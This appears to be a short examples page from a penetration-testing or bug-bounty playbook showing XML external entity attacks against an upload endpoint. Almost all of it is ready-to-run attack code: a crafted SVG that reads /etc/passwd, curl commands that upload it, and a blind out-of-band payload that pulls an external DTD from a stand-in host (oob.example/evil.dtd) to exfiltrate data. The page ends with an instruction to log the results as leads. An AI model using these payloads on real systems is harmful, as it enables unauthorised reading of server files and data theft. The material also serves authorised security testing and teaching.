# xxe — Examples

Upload endpoint accepting SVG/XML at `https://app.target.com/api/upload`.

```bash
D=target.com
cat > /tmp/xxe.svg <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>
EOF
curl -s -b 'session=you' -F 'file=@/tmp/xxe.svg;type=image/svg+xml' "https://app.$D/api/upload" | head -c 300; echo

# blind OOB via external DTD (interactsh/collaborator URL oob.example)
cat > /tmp/xxe-blind.xml <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY % dtd SYSTEM "http://oob.example/evil.dtd"> %dtd; ]>
<r>&send;</r>
EOF
curl -s -b 'session=you' -X POST "https://app.$D/api/import" -H 'Content-Type: application/xml' --data-binary @/tmp/xxe-blind.xml
# watch oob.example for the callback -> blind XXE confirmed
```

Log to `xxe-leads.json` + `notes/session-<date>.md`.
